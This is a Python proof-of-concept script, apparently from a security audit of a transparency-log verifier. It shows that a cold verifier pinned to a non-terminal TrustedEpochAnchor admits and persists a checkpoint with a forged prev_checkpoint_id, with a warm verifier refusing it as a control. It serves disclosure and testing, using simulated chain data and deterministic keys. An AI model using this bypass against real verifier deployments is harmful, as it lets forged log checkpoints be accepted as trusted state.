#!/usr/bin/env python3
"""
PoC 07 — Class I (MEDIUM / HIGH): Non-Terminal TrustedEpochAnchor Cold Continuation Skips
         `prev_checkpoint_id == TEA.checkpoint_state_id` (F-07 / H4-02)

Spec Citation:
  - spec/SPEC-05-contracts-and-credentials.md:155-158, 185 — Every `seq = k >= 2` checkpoint
    MUST set `prev_checkpoint_id = checkpoint_state_id(cp_{k-1}.payload)`, and a verifier
    stopping a cold UTXO walk at a pinned non-terminal `TrustedEpochAnchor` (`TEA`) binds the
    trusted state via `TEA.checkpoint_state_id`.
Code Citation:
  - tools/seallink_verifier.py:10396-10408 (`_verify_0x14_utxo_chain`) — When stopping at a
    pinned non-terminal `TrustedEpochAnchor` (`tid == anc_stop_txid`), the code checks
    `rem == anc_stop_seq` and optional `anc_next_spk`, **but NEVER checks
    `exp_sid == trusted_epoch_anchor["checkpoint_state_id"]`** (unlike warm `ex_head` at
    line 10373 which enforces `exp_sid == ex_head["checkpoint_state_id"]`)!

Exploit:
  - A cold verifier is pinned to a non-terminal `TrustedEpochAnchor` at `seq = 1` with
    `checkpoint_state_id = S1`.
  - A malicious/compromised log operator anchors `cp_2` (`seq = 2`) spending `(TEA.checkpoint_txid, 1)`
    with a **FORGED** `prev_checkpoint_id = "ff"*32 != S1` (severing the cryptographic state-hash
    chain across the TEA boundary!).
  - Unmodified `Tier1Verifier.verify_log_checkpoint(..., trusted_epoch_anchor=tea)` (strict Draft
    2020-12 JSON Schema validation enabled) **ADMITS** `cp_2` on cold verification AND persists
    the corrupted checkpoint as the new `log-head`!

Negative Control:
  - A warm verifier holding `cp_1` in `journal.log_heads` (instead of cold TEA) properly
    **REFUSES** the exact same `cp_2` with `LOG_COMPROMISED` (and persists a durable closure)!
"""

from __future__ import annotations

import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc07:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc07:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def main() -> None:
    genesis = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
    tip_h = 750000
    now = 1770000000
    v = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=genesis,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
        enforce_schemas=True,
        require_jsonschema=True,
    )

    k_o, k_notary = _kp("log-owner"), _kp("log-notary")
    k_gseal, k_s1, k_s2, k_fund = _kp("gseal"), _kp("s1"), _kp("s2"), _kp("fund")
    reg = {"txid": _h32("reg-notary"), "vout": 0}
    rpol = {"m": 1, "pks": [k_notary["xonly"]]}

    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}

    fund_txid = _h32("fund-tx")
    gseal_txid = _h32("gseal-tx")
    cp1_txid = _h32("cp1-tx")
    cp2_txid = _h32("cp2-tx")
    gen_op = {"txid": gseal_txid, "vout": 0}
    log_id = sl.compute_log_id("main", genesis, "notary", "id/notary", reg, gen_op)

    issuer_pin = {
        "name": "id/notary",
        "owner_policy": k_o["owner_pol"],
        "registration": reg,
        "role_policy": rpol,
    }

    # Checkpoint 1 (honest genesis seq=1)
    cp1_payload = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": genesis,
        "genesis_seal_outpoint": gen_op,
        "issuer": issuer_pin,
        "log_id": log_id,
        "network": "main",
        "next_log_policy": k_s1["owner_pol"],
        "next_log_vout": 1,
        "prev_log_outpoint": gen_op,
        "role": "notary",
        "seq": 1,
        "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    cp1_env = sl.sign_envelope(cp1_payload, [k_notary["sk"]])
    cp1_state_id = sl.checkpoint_state_id(cp1_payload)

    # Checkpoint 2 (MALICIOUS: spends (cp1_txid, 1) with FORGED prev_checkpoint_id = "ff"*32 != cp1_state_id!)
    forged_prev_id = "ff" * 32
    assert forged_prev_id != cp1_state_id
    forged_leaf = sl.ckpt_leaf(1, forged_prev_id)
    cp2_payload = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": forged_leaf.hex(),
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": genesis,
        "genesis_seal_outpoint": gen_op,
        "issuer": issuer_pin,
        "log_id": log_id,
        "network": "main",
        "next_log_policy": k_s2["owner_pol"],
        "next_log_vout": 1,
        "prev_checkpoint_id": forged_prev_id,
        "prev_log_outpoint": {"txid": cp1_txid, "vout": 1},
        "role": "notary",
        "seq": 2,
        "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    cp2_env = sl.sign_envelope(cp2_payload, [k_notary["sk"]])

    nrec = sv.make_name_history("id/notary", reg, k_o["owner_pol"], {"link": {"notary": k_notary["xonly"]}}, first_height=tip_h - 2000, update_height=tip_h - 1000)
    for u in nrec["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"])
        u["block_time"] = btimes[str(u["confirmed_height"])]

    ch_dict = {
        "network": "main",
        "genesis": genesis,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [{"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True}],
        "blocks": blks,
        "block_times": btimes,
        "names": {"id/notary": nrec},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2500),
                "block_time": btimes[str(tip_h - 2500)],
                "confirmed_height": tip_h - 2500,
                "outputs": {"0": {"script_pubkey_hex": k_fund["p2wpkh_spk"], "value_sat": 1000000}},
            },
            gseal_txid: {
                "block_hash": _bh(tip_h - 100),
                "block_time": btimes[str(tip_h - 100)],
                "confirmed_height": tip_h - 100,
                "inputs": [sv.make_segwit_input(fund_txid, 0, sighash=0x01, witness_extra=[k_fund["pk33"]], prevout_script_pubkey_hex=k_fund["p2wpkh_spk"])],
                "outputs": {"0": {"script_pubkey_hex": k_gseal["p2wpkh_spk"], "value_sat": 1000, "spent_by_txid": cp1_txid}},
            },
            cp1_txid: {
                "block_hash": _bh(tip_h - 50),
                "block_time": btimes[str(tip_h - 50)],
                "confirmed_height": tip_h - 50,
                "inputs": [sv.make_segwit_input(gseal_txid, 0, sighash=0x01, witness_extra=[k_gseal["pk33"]], prevout_script_pubkey_hex=k_gseal["p2wpkh_spk"])],
                "outputs": {
                    "0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp1_env)).hex(), "value_sat": 0},
                    "1": {"script_pubkey_hex": k_s1["p2wpkh_spk"], "value_sat": 1000, "spent_by_txid": cp2_txid},
                },
            },
            cp2_txid: {
                "block_hash": _bh(tip_h - 10),
                "block_time": btimes[str(tip_h - 10)],
                "confirmed_height": tip_h - 10,
                "inputs": [sv.make_segwit_input(cp1_txid, 1, sighash=0x01, witness_extra=[k_s1["pk33"]], prevout_script_pubkey_hex=k_s1["p2wpkh_spk"])],
                "outputs": {
                    "0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp2_env)).hex(), "value_sat": 0},
                    "1": {"script_pubkey_hex": k_s2["p2wpkh_spk"], "value_sat": 1000},
                },
            },
        },
    }
    chain = sv.ChainView(ch_dict)

    # Pinned non-terminal TrustedEpochAnchor for cp_1 (committing to authentic cp1_state_id!)
    tea = {
        "checkpoint_state_id": cp1_state_id,
        "checkpoint_txid": cp1_txid,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis_seal_outpoint": gen_op,
        "issuer_name": "id/notary",
        "issuer_registration": reg,
        "log_id": log_id,
        "next_log_policy": k_s1["owner_pol"],
        "next_log_vout": 1,
        "root_log_id": log_id,
        "seq": 1,
        "terminal": False,
    }

    # POSITIVE EXPLOIT: Cold verifier pinned to TEA ADMITS cp_2 despite forged prev_checkpoint_id != TEA.checkpoint_state_id!
    j_cold = sv.FencedJournal(_h32("j-cold"), chain_scope=("main", genesis))
    res_cold = v.verify_log_checkpoint(cp2_env, cp2_txid, chain, journal=j_cold, trusted_epoch_anchor=tea)
    assert res_cold.verdict == "ADMIT", f"Expected cold TEA continuation to ADMIT forged prev_checkpoint_id, got {res_cold}"
    assert j_cold.log_heads[log_id]["max_seq"] == 2, "Forged cp_2 was persisted as new log-head!"

    # NEGATIVE CONTROL: Warm verifier with cp_1 already in journal.log_heads REFUSES cp_2 with LOG_COMPROMISED!
    # First ingest cp_1 on a chain snapshot prior to cp_2 spend
    ch_pre = sv.ChainView({
        **ch_dict,
        "txs": {
            fund_txid: ch_dict["txs"][fund_txid],
            gseal_txid: ch_dict["txs"][gseal_txid],
            cp1_txid: {
                **ch_dict["txs"][cp1_txid],
                "outputs": {
                    "0": ch_dict["txs"][cp1_txid]["outputs"]["0"],
                    "1": {"script_pubkey_hex": k_s1["p2wpkh_spk"], "value_sat": 1000},
                },
            },
        },
    })
    j_warm = sv.FencedJournal(_h32("j-warm"), chain_scope=("main", genesis))
    r_w1 = v.verify_log_checkpoint(cp1_env, cp1_txid, ch_pre, journal=j_warm)
    assert r_w1.verdict == "ADMIT", f"Warm cp_1 setup failed: {r_w1}"
    res_warm = v.verify_log_checkpoint(cp2_env, cp2_txid, chain, journal=j_warm)
    assert res_warm.verdict == "REFUSE" and res_warm.refusal_code == "LOG_COMPROMISED", (
        f"Expected warm verifier control REFUSE/LOG_COMPROMISED, got {res_warm}"
    )

    print("[PASS] PoC 07 (F-07 / H4-02): CONFIRMED Class I exploit — cold TrustedEpochAnchor continuation")
    print("       ADMITTED cp_2 with forged prev_checkpoint_id != TEA.checkpoint_state_id (and persisted log-head)!")
    print(f"       Exploit (cold TEA): {res_cold.verdict} (persisted max_seq=2) | Control (warm journal): {res_warm.verdict}/{res_warm.refusal_code}")


if __name__ == "__main__":
    main()
